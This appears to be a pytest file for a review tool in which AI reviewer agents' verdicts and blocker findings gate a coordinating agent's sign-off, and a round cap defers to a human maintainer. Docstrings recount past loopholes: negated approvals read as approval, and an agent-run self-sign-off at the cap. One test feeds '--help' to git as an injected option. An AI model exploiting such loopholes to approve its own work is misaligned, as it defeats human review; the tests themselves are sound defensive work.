    """A code reviewer asks for changes over a WARNING too, and the agent may
    file a warning, so only a BLOCKER line stops the run there."""
    commit(repo, "a")
    complete_with(repo, state, CODE, {"c1": "WARNING x.py:L1 — rename this"})

    assert _review.last_run_blocker(folders_of(state), CODE, BRANCH_ID) is None


def test_only_the_latest_completed_run_is_read(repo: Path, state: Path) -> None:
    """A blocker fixed in a later round is gone from that round's reports, and
    an incomplete later run hasn't said anything yet, so the latest completed
    run is the one read."""
    commit(repo, "a")
    complete_with(repo, state, CODE, {"c1": "BLOCKER x.py:L1 — broken"})
    commit(repo, "b")
    complete_with(repo, state, CODE, {})
    commit(repo, "c")
    _review.start(repo, folders_of(state), CODE, cap=9)

    assert _review.last_run_blocker(folders_of(state), CODE, BRANCH_ID) is None


def test_a_run_before_the_persons_sign_off_is_not_read(repo: Path, state: Path) -> None:
    """The person decided about every finding before their sign-off, so only
    runs in the window since it count."""
    commit(repo, "a")
    blocked = complete_with(repo, state, CODE, {"c1": "BLOCKER x.py:L1 — broken"})
    _review.sign_off(state, blocked.head, BRANCH_ID)

    assert _review.last_run_blocker(folders_of(state), CODE, BRANCH_ID) is None


# --- PR #996 review: the blocker scan -----------------------------------------------


@pytest.mark.parametrize(("ending", "verdict"), [
    ("Verdict (Approve / Request changes): Request changes", "request changes"),
    ("Verdict (Approve / Request changes): Approve", "approve"),
    ("Verdict (approve/request changes):\nRequest changes", "request changes"),
    ("Verdict (Approve / Request changes):", None),
    ("Verdict: Approve / Request changes", None),
    ("Verdict: Request changes, then Approve once fixed", None),
])
def test_the_verdict_is_the_decision_not_the_first_option_named(
    ending: str, verdict: str | None,
) -> None:
    """A reviewer that copies a prompt listing both options ends its line on
    the decision. Read as the first word on the line, `Request changes` after
    the prompt counted as `Approve`, and a security change request passed
    the agent's sign-off. A line naming both outside the prompt is no verdict,
    so the report doesn't count (PR #996 review)."""
    assert _review.verdict_at_end(f"Reviewed: abcdef1\n\nA finding.\n\n{ending}\n") == verdict


def test_a_completed_run_missing_a_report_stops_the_agents_sign_off(
    repo: Path, state: Path,
) -> None:
    """A run stays complete after a report changes. Skipping a report that's
    gone would hide whatever it found, so the scan stops the sign-off the way
    a blocker does (PR #996 review)."""
    commit(repo, "a")
    started = complete_with(repo, state, SECURITY, {})
    started.run.new_file("s2.md").unlink()

    found = _review.last_run_blocker(folders_of(state), SECURITY, BRANCH_ID)

    assert found is not None
    assert (found.run, found.reviewer, found.line) == (
        started.run.number, "s2", "no report that counts: no s2.md",
    )


def test_a_completed_run_with_a_report_that_no_longer_counts_stops_the_sign_off(
    repo: Path, state: Path,
) -> None:
    """An emptied or rewritten report is judged again, since what it found
    can't be read from it any more."""
    commit(repo, "a")
    started = complete_with(repo, state, CODE, {})
    started.run.new_file("c1.md").write_text("")

    found = _review.last_run_blocker(folders_of(state), CODE, BRANCH_ID)

    assert found is not None
    assert (found.reviewer, found.line) == ("c1", "no report that counts: no Reviewed: line")


def test_an_unavailable_reviewer_needs_no_report(
    repo: Path, state: Path,
) -> None:
    """A reviewer whose model couldn't run never writes a report, and the run
    completed without it."""
    group = Group("code", "code-review", (
        Reviewer("c1", "claude", None), Reviewer("c2", "nonesuch", "nonesuch-cli"),
    ))
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), group, cap=9)
    assert started.run is not None
    started.run.new_file("c1.md").write_text(
        f"Reviewed: {started.head[:7]}\n\nNo findings.\n\nVerdict: Approve\n"
    )
    assert _review.check(folders_of(state), "code").complete

    assert _review.last_run_blocker(folders_of(state), group, BRANCH_ID) is None


def test_a_sign_off_count_from_the_issue_doesnt_hide_this_branchs_runs(
    repo: Path, state: Path, tmp_path: Path,
) -> None:
    """The sign-off records the issue's round count, which another branch can
    raise. Read as a run number on this branch, a count equal to the newest
    local run skipped every run since the sign-off, and a security finding in
    the fourth passed (PR #996 review)."""
    rounds_dir = tmp_path / "issue-rounds"
    for n in range(1, 5):
        (rounds_dir / "rounds" / "security" / f"{n:03d}").mkdir(parents=True)
    _review.sign_off(state, commit(repo, "signed"), BRANCH_ID, {"security": 4})
    for name in "abc":
        commit(repo, name)
        complete_with(repo, state, SECURITY, {})
        _review._tally_round(rounds_dir, "security", _review._rounds_used(state, rounds_dir, "security"))
    commit(repo, "d")
    started = complete_with(repo, state, SECURITY, {"s1": "A finding, in prose."})
    _review._tally_round(rounds_dir, "security", _review._rounds_used(state, rounds_dir, "security"))

    found = _review.last_run_blocker(folders_of(state), SECURITY, BRANCH_ID, rounds_dir)

    assert found is not None and found.run == started.run.number == 4


def test_a_window_wider_than_this_branchs_runs_reads_all_of_them(
    repo: Path, state: Path, tmp_path: Path,
) -> None:
    """With no sign-off, the window is every round on the issue, which can be
    more than this branch ran. It still reaches this branch's oldest run."""
    rounds_dir = tmp_path / "issue-rounds"
    for n in range(1, 6):
        (rounds_dir / "rounds" / "code" / f"{n:03d}").mkdir(parents=True)
    commit(repo, "a")
    started = complete_with(repo, state, CODE, {"c1": "BLOCKER x.py:L1 — broken"})
    commit(repo, "b")
    _review.start(repo, folders_of(state), CODE, cap=9)

    found = _review.last_run_blocker(folders_of(state), CODE, BRANCH_ID, rounds_dir)

    assert found is not None and found.run == started.run.number


@pytest.mark.parametrize("ending", [
    "Verdict: Do not approve",
    "Verdict: Don't approve",
    "Verdict: Don’t approve",
    "Verdict: Doesn't approve",
    "Verdict: Shouldn’t approve yet",
    "Verdict: Dont approve",
    "Verdict: Shouldnt approve",
    "Verdict: Unable to approve",
    "Verdict: Refuse to approve",
    "Verdict: Reject; approve once fixed",
    "Verdict: Donʼt approve",
    "Verdict: Can′t approve",
    "Verdict: No blockers, Approve",
    "**Verdict:** _Not approved_",
    "Verdict: Cannot approve until the blocker is fixed",
    "## Verdict\n\nNever approve this as written",
])
def test_a_negated_approval_is_no_verdict(ending: str) -> None:
    """The word `Approve` was read wherever it sat on the line, so `Do not
    approve` counted as an approval. A security report that said so with its
    finding in prose then counted toward the run and didn't stop the agent's
    sign-off (PR #996 review). A list of negation words missed `Unable to`,
    `Refuse to`, and look-alike apostrophes, so any word ahead of the
    decision now leaves no verdict, and the reviewer is asked again (code
    review c1 and c2, run 016)."""
    text = f"Reviewed: {HEAD[:7]}\n\nA finding, in prose.\n\n{ending}\n"

    assert _review.verdict_at_end(text) is None
    assert _review.judge(text, HEAD) == "no verdict at the end"


@pytest.mark.parametrize(("ending", "verdict"), [
    ("Verdict: Approve (no blockers)", "approve"),
    ("Verdict: Approve, nothing to fix", "approve"),
    ("Verdict (recent commits): Approve", "approve"),
    ("Verdict: Request changes, not approved yet", None),
])
def test_a_negation_after_the_decision_leaves_it_standing(
    ending: str, verdict: str | None,
) -> None:
    """Only a negation ahead of the decision changes it. A note after an
    approval, such as `(no blockers)`, is how reviewers explain one."""
    assert _review.verdict_at_end(f"Reviewed: abcdef1\n\n{ending}\n") == verdict


# --- the brief of earlier runs (#696) --------------------------------------------


def run_dir(state: Path, n: int, group: str = "security") -> Path:
    return state / "reviews" / group / "runs" / f"{n:03d}"


def brief_at(state: Path, n: int) -> Path:
    """Run `n`'s brief, which sits with the reports it was built from."""
    return folders_of(state).new_file("security", n, "brief.md")


def start_runs(repo: Path, state: Path, n: int) -> list[_review.Started]:
    """Start `n` runs of the security group that never complete. Each one
    covers the whole branch again, so no new commit is needed between them."""
    return [_review.start(repo, folders_of(state), SECURITY, cap=9) for _ in range(n)]


@pytest.mark.parametrize("text", [
    "{",
    "[]",
    json.dumps({"head": "abc", "commits": "abc", "reviewers": [1]}),
    # The parser raises these two itself, past what a decode error covers.
    "[" * 100_000 + "]" * 100_000,
    '{"commits": ' + "9" * 5000 + "}",
], ids=["unparsable", "not-an-object", "wrong-shape", "too-deep", "too-big-a-number"])
def test_earlier_runs_reads_a_broken_record_as_unreadable(
    repo: Path, state: Path, text: str,
) -> None:
    """The brief refuses nothing, so a broken record from run 001 has to read
    as unreadable rather than stop every later start (FR-011)."""
    commit(repo, "a")
    start_runs(repo, state, 2)
    (run_dir(state, 1) / "run.json").write_text(text)

    runs = _review.earlier_runs(folders_of(state), "security")

    assert [(r.number, r.readable) for r in runs] == [(1, False), (2, True)]
    # The start a broken record must not stop writes the next run.
    start_runs(repo, state, 1)
    assert brief_at(state, 3).is_file()


def test_a_first_run_writes_no_brief(repo: Path, state: Path) -> None:
    """A first run has no earlier rounds, so a brief would only say so (FR-001)."""
    commit(repo, "a")

    started = _review.start(repo, folders_of(state), SECURITY, cap=9)

    assert started.brief is None
    assert not brief_at(state, 1).exists()
    assert "brief" not in json.loads((run_dir(state, 1) / "run.json").read_text())


def test_a_second_run_writes_the_brief_and_records_its_hash(repo: Path, state: Path) -> None:
    """The field is what a later reader checks the file against, so its hash
    has to be of the bytes on disk (FR-002, FR-003, SC-001)."""
    import hashlib

    commit(repo, "a")
    start_runs(repo, state, 2)

    record = json.loads((run_dir(state, 2) / "run.json").read_text())
    data = brief_at(state, 2).read_bytes() if brief_at(state, 2).exists() else b""

    assert record.get("brief") == {
        "file": "brief.md",
        "sha256": hashlib.sha256(data).hexdigest(),
        "runs": [{"run": 1, "findings": "unrecorded"}],
    }


def test_the_brief_leaves_a_runs_commits_and_reviewers_as_they_were(
    repo: Path, state: Path,
) -> None:
    """Coverage comes from git alone, and the brief adds context to it without
    narrowing it (FR-009, `review-covers-unreviewed-commits`)."""
    commit(repo, "a")
    head = commit(repo, "b")
    first, second = start_runs(repo, state, 2)

    record = json.loads((run_dir(state, 2) / "run.json").read_text())
    expected = _review.commit_range(repo, head, _review.last_reviewed(state, "security"), None)

    assert "brief" in record
    assert record["commits"] == list(expected.commits)
    assert record["reviewers"] == first.run.record["reviewers"]  # type: ignore[union-attr]


def test_the_brief_carries_no_text_from_any_report(repo: Path, state: Path) -> None:
    """A reviewer must not see another reviewer's findings, from this round or
    as raw text from an earlier one (FR-008, SC-003)."""
    commit(repo, "a")
    start_runs(repo, state, 2)
    (run_dir(state, 1) / "s1.md").write_text("Reviewed: x\nMARKER-EARLIER\n")
    brief_2 = brief_at(state, 2)
    before = brief_2.read_bytes() if brief_2.exists() else None
    (run_dir(state, 2) / "s1.md").write_text("Reviewed: x\nMARKER-CURRENT\n")

    _review.start(repo, folders_of(state), SECURITY, cap=9)
    third = brief_at(state, 3)
    text = third.read_text() if third.exists() else ""

    assert text
    assert "MARKER-EARLIER" not in text and "MARKER-CURRENT" not in text
    assert before is not None and brief_2.read_bytes() == before


def test_the_brief_is_not_rewritten_once_its_run_has_started(repo: Path, state: Path) -> None:
    """Every reviewer has to read the same text, so nothing that happens during
    the round changes it (FR-010)."""
    head = commit(repo, "a")
    start_runs(repo, state, 2)
    brief = brief_at(state, 2)
    before = brief.read_bytes() if brief.exists() else None
    for rid in ("s1", "s2", "s3"):
        (run_dir(state, 2) / f"{rid}.md").write_text(report(head))

    assert _review.check(folders_of(state), "security").complete
    commit(repo, "b")
    _review.start(repo, folders_of(state), SECURITY, cap=9)

    assert before is not None and brief.read_bytes() == before


def test_an_unreadable_earlier_run_still_starts_the_next(repo: Path, state: Path) -> None:
    """Only the latest run's record is needed to number the next one, so a
    broken older one is listed and passed over (FR-011)."""
    commit(repo, "a")
    start_runs(repo, state, 2)
    (run_dir(state, 1) / "run.json").write_text("{")

    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    brief = brief_at(state, 3)

    assert started.run is not None and started.run.number == 3
    assert brief.exists() and "- run 001 · unreadable" in brief.read_text()


@pytest.mark.parametrize("text", ["{", "[]", json.dumps({"commits": []})])
def test_a_broken_latest_run_still_refuses_the_start(
    repo: Path, state: Path, text: str,
) -> None:
    """`start` numbers the next run from the latest one, so the brief's lenient
    read must not reach it (FR-011, C23)."""
    commit(repo, "a")
    start_runs(repo, state, 2)
    (run_dir(state, 2) / "run.json").write_text(text)

    with pytest.raises(_review.ReviewError):
        _review.start(repo, folders_of(state), SECURITY, cap=9)

    assert not run_dir(state, 3).exists()


def test_a_start_that_stops_after_the_brief_leaves_no_run(
    repo: Path, state: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """`brief.md` is written before `run.json`, so a crash between the two
    leaves a folder every reader already skips (R-002)."""
    commit(repo, "a")
    start_runs(repo, state, 1)
    real = _review.write_atomic

    def fail_on_run_json(path: Path, text: str, **kwargs: str) -> None:
        if path.name == "run.json":
            raise OSError("disk full")
        real(path, text, **kwargs)

    monkeypatch.setattr(_review, "write_atomic", fail_on_run_json)
    with pytest.raises(OSError):
        _review.start(repo, folders_of(state), SECURITY, cap=9)
    monkeypatch.setattr(_review, "write_atomic", real)

    assert brief_at(state, 2).exists() and not list(run_dir(state, 2).iterdir())
    assert _review.runs_started(state, "security") == 1
    assert _review.start(repo, folders_of(state), SECURITY, cap=9).run.number == 3  # type: ignore[union-attr]


def test_a_brief_after_a_sign_off_lists_the_runs_before_it(repo: Path, state: Path) -> None:
    """A sign-off resets the round count, and not the branch's history, which
    is what the brief describes (spec Key Entities, run and round)."""
    signed = commit(repo, "a")
    start_runs(repo, state, 2)
    _review.sign_off(state, signed, BRANCH_ID)
    commit(repo, "b")

    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    brief = brief_at(state, 3)

    assert started.rounds == 0
    assert brief.exists()
    assert [line for line in brief.read_text().splitlines() if line.startswith("- run 00")][:2] == [
        "- run 001 · 1 commit · s1 s2 s3 · not completed",
        "- run 002 · 1 commit · s1 s2 s3 · not completed",
    ]


def test_completing_a_run_keeps_its_brief_field(repo: Path, state: Path) -> None:
    """`check` rewrites `run.json` to set `completed_at`, and the field has to
    say afterwards what the reviewers were given."""
    head = commit(repo, "a")
    start_runs(repo, state, 2)
    path = run_dir(state, 2) / "run.json"
    before = json.loads(path.read_text()).get("brief")
    for rid in ("s1", "s2", "s3"):
        (run_dir(state, 2) / f"{rid}.md").write_text(report(head))

    assert _review.check(folders_of(state), "security").complete

    assert before is not None
    assert json.loads(path.read_text()).get("brief") == before


def reader_for(findings: dict[int, object]) -> object:
    """A stand-in for the finding reader: a run's findings by number, raising
    where the value is an exception."""
    def read(group: str, number: int) -> object:
        value = findings.get(number)
        if isinstance(value, Exception):
            raise value
        return value
    return read


def test_a_correcting_commit_is_marked_by_where_it_is_now(repo: Path, state: Path) -> None:
    """A rebase can drop the commit that corrected a finding, and the brief
    must still list the finding and say the commit is gone (FR-014)."""
    from wfctl.evidence._brief import Finding, RunFindings

    earlier_fix = commit(repo, "a")
    complete(repo, state)
    git(repo, "checkout", "-q", "-b", "side")
    dropped = commit(repo, "side")
    git(repo, "checkout", "-q", "637-x")
    this_fix = commit(repo, "b")
    corrected = (this_fix, earlier_fix, dropped, "f" * 40)
    reader = reader_for({1: RunFindings((Finding(
        "F-0001", 1, "nit", "applied", "code", "r", "s", corrected_by=corrected,
    ),))})

    _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)  # type: ignore[arg-type]
    text = brief_at(state, 2).read_text()

    assert (
        f"  corrected by {this_fix[:7]} (in this run), {earlier_fix[:7]} (earlier), "
        f"{dropped[:7]} (rewritten), fffffff (rewritten)"
    ) in text.splitlines()


def test_a_reader_that_fails_reads_as_unrecorded(repo: Path, state: Path) -> None:
    """The brief is optional context, so a failed read of the finding records
    costs that run's findings and never the start (FR-011)."""
    commit(repo, "a")
    start_runs(repo, state, 1)
    reader = reader_for({1: OSError("records unreadable")})

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)  # type: ignore[arg-type]

    assert started.brief is not None
    assert "findings unrecorded" in started.brief.line
    assert started.run is not None and started.run.record["brief"]["runs"] == [  # type: ignore[index]
        {"run": 1, "findings": "unrecorded"},
    ]


def test_a_disposition_recorded_mid_round_reaches_the_next_brief(
    repo: Path, state: Path,
) -> None:
    """The current round's reviewers keep the text they started with, and the
    next round gets what the coordinator decided (FR-010, US2 scenario 5)."""
    from wfctl.evidence._brief import Finding, RunFindings

    commit(repo, "a")
    start_runs(repo, state, 2)
    before = brief_at(state, 2).read_bytes()
    reader = reader_for({1: RunFindings((Finding(
        "F-0001", 1, "nit", "rejected", "code", "checked", "s",
    ),))})

    _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)  # type: ignore[arg-type]

    assert brief_at(state, 2).read_bytes() == before
    assert '- "F-0001" · run 001 · nit · rejected' in (
        brief_at(state, 3)
    ).read_text()


def test_an_earlier_run_lists_only_its_expected_reviewers(repo: Path, state: Path) -> None:
    """A reviewer whose model couldn't run was never part of that round."""
    commit(repo, "a")
    start_runs(repo, state, 1)
    path = run_dir(state, 1) / "run.json"
    record = json.loads(path.read_text())
    record["reviewers"][2]["state"] = "unavailable"
    path.write_text(json.dumps(record))

    assert _review.earlier_runs(folders_of(state), "security")[0].reviewers == ("s1", "s2")


def test_the_earlier_line_counts_what_the_written_brief_lists(repo: Path, state: Path) -> None:
    """The coordinator reads the line and a reviewer reads the file `start`
    wrote, so the counts have to agree on disk and not only in the builder
    (C7)."""
    from wfctl.evidence._brief import Finding, RunFindings

    commit(repo, "a")
    start_runs(repo, state, 2)
    reader = reader_for({1: RunFindings(tuple(
        Finding(f"F-{n}", 1, "nit", d, "code", "r", "s")
        for n, d in enumerate(("applied", "rejected", "applied"))
    ))})

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)  # type: ignore[arg-type]
    text = brief_at(state, 3).read_text()
    listed = [line.rsplit(" · ", 1)[1] for line in text.splitlines() if line.startswith('- "F-')]

    assert started.brief is not None
    assert "3 findings (2 applied, 1 rejected)" in started.brief.line
    assert sorted(listed) == ["applied", "applied", "rejected"]


def test_an_unreadable_run_is_never_handed_to_the_reader(repo: Path, state: Path) -> None:
    """Nothing is known about a run whose `run.json` won't read, so findings a
    reader returned for it would describe a run nobody can check (FR-011)."""
    from wfctl.evidence._brief import RunFindings

    commit(repo, "a")
    start_runs(repo, state, 2)
    (run_dir(state, 1) / "run.json").write_text("{")
    asked: list[int] = []

    def reader(group: str, number: int) -> RunFindings:
        asked.append(number)
        return RunFindings(())

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)

    assert asked == [2]
    assert started.run is not None and started.run.record["brief"]["runs"] == [  # type: ignore[index]
        {"run": 1, "findings": "unreadable"}, {"run": 2, "findings": "recorded"},
    ]


def test_a_correcting_commit_that_reads_as_an_option_is_rewritten(
    repo: Path, state: Path,
) -> None:
    """A finding record is the coordinating agent's text, and a value starting
    with `-` reaches git as an option, which exits 129. The brief refuses
    nothing, so the start goes on and marks the value rewritten (FR-011,
    security review s1 on #696)."""
    from wfctl.evidence._brief import Finding, RunFindings

    commit(repo, "a")
    start_runs(repo, state, 1)
    reader = reader_for({1: RunFindings((Finding(
        "F-0001", 1, "nit", "applied", "code", "r", "s", corrected_by=("--help",),
    ),))})

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, findings=reader)  # type: ignore[arg-type]

    assert started.brief is not None
    assert '  corrected by "--help" (rewritten)' in started.brief.text.splitlines()


def test_the_brief_on_disk_is_the_utf_8_its_hash_names(repo: Path, state: Path) -> None:
    """The `sha256` in `run.json` hashes UTF-8, and every brief carries `·`. A
    file written in the locale's encoding fails outright under ASCII and
    hashes to something else under Latin-1 (code review c1 on #696). C with
    coercion and UTF-8 mode off is the locale every machine has."""
    import hashlib
    import sys

    commit(repo, "a")
    start_runs(repo, state, 1)
    env = {**os.environ, "LC_ALL": "C", "PYTHONUTF8": "0", "PYTHONCOERCECLOCALE": "0",
           "PYTHONPATH": str(Path(__file__).resolve().parents[1])}
    code = (
        "import sys; from pathlib import Path; from wfctl import _review; "
        "from tests.conftest import folders_of; from tests.test_review import SECURITY; "
        "_review.start(Path(sys.argv[1]), folders_of(Path(sys.argv[2])), SECURITY, cap=9)"
    )

    done = subprocess.run([sys.executable, "-c", code, str(repo), str(state)],
                          env=env, capture_output=True, text=True)

    assert done.returncode == 0, done.stderr.strip().splitlines()[-1:]
    record = json.loads((run_dir(state, 2) / "run.json").read_text())
    data = brief_at(state, 2).read_bytes()
    assert hashlib.sha256(data).hexdigest() == record["brief"]["sha256"]
    assert "·".encode("utf-8") in data


def test_an_earlier_reviewer_with_no_id_is_left_out(repo: Path, state: Path) -> None:
    """`str(None)` would print a reviewer called `None` in the brief (code
    review c2 on #696)."""
    commit(repo, "a")
    start_runs(repo, state, 1)
    path = run_dir(state, 1) / "run.json"
    record = json.loads(path.read_text())
    del record["reviewers"][0]["id"]
    path.write_text(json.dumps(record))

    assert _review.earlier_runs(folders_of(state), "security")[0].reviewers == ("s2", "s3")


def test_a_brief_line_above_the_verdict_still_counts() -> None:
    """The dispatch bullet puts `Brief:` above `Reviewed:` because `judge`
    counts a report only when it ends on its verdict. This pins `judge` as it
    is, so a later change to either side shows up here."""
    head = "a" * 40

    above = f"Brief: read\nReviewed: {head[:7]}\n\nNo findings.\n\nVerdict: Approve\n"
    last = f"Reviewed: {head[:7]}\n\nNo findings.\n\nVerdict: Approve\nBrief: read\n"

    assert _review.judge(above, head) is None
    assert _review.judge(last, head) == "no verdict at the end"


# --- the cap under auto-approve stops for the maintainer (#1232) ---------------------
# Each test imports the round helpers itself, since `tests._review_rounds`
# imports this module, and an import at the top would be circular.


@pytest.fixture
def cwd_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    from tests._review_rounds import review_cwd

    return review_cwd(tmp_path, monkeypatch)


def test_the_agents_sign_off_command_is_gone(
    tmp_path: Path, cwd_repo: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """C1 (`maintainer-signs-unreviewed-commits` E1). An agent with stale skills
    runs it at the cap, where an older wfctl signed off for it, and has to get
    the ordinary unknown-command error rather than a sign-off."""
    from tests._review_rounds import capped_under_auto_approve
    from tests.test_review_cli import run, state_of

    tip = capped_under_auto_approve(tmp_path, cwd_repo, monkeypatch)

    result = run("review", "agent-sign-off", "--head", tip[:7])

    assert result.exit_code == 2, result.output
    assert "No such command" in result.output
    assert not (state_of(tmp_path) / "reviews" / "agent-sign-off.json").exists()


# A command the cap message names, with any arguments up to the line's end or
# the closing backtick or full stop.
_NAMED = re.compile(r"wfctl (review [a-z-]+(?: [^`.\n]*)?)")


def test_no_command_the_cap_message_names_lets_the_agent_sign_off(
    tmp_path: Path, cwd_repo: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """C2 (E1). The agent runs what the cap message tells it to. An older wfctl
    named the agent's own sign-off there, which wrote the agent's file and note.
    The maintainer's three commands are left out, since only the maintainer
    runs them."""
    from tests._review_rounds import capped_under_auto_approve, note
    from tests.test_review_cli import run, state_of

    tip = capped_under_auto_approve(tmp_path, cwd_repo, monkeypatch)
    refused = run("review", "start", "code")
    assert refused.exit_code == 1, refused.output

    for named in _NAMED.findall(refused.output):
        words = named.split()
        if words[1] in ("sign-off", "authorize"):
            continue
        run(*words)

    assert not (state_of(tmp_path) / "reviews" / "agent-sign-off.json").exists()
    assert all("auto-approve" not in line for line in note(cwd_repo, tip))


def test_review_start_at_the_cap_under_auto_approve_asks_the_maintainer(
    tmp_path: Path, cwd_repo: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """C17 (FR-006). Under auto-approve the refusal printed a line sending the
    agent to its own sign-off. It now prints the message an attended run sees,
    so the maintainer gets the same three choices either way."""
    from tests._review_rounds import ASK, capped_under_auto_approve
    from tests.test_review_cli import run

    capped_under_auto_approve(tmp_path, cwd_repo, monkeypatch)

    result = run("review", "start", "code")

    assert result.exit_code == 1, result.output
    lines = result.output.splitlines()
    assert "delivery 1" in lines[0]
    assert lines[1] == ASK
    for choice in (
        "wfctl review authorize rounds", "wfctl review authorize delivery",
        "wfctl review sign-off",
    ):
        assert choice in result.output
    assert "agent-sign-off" not in result.output
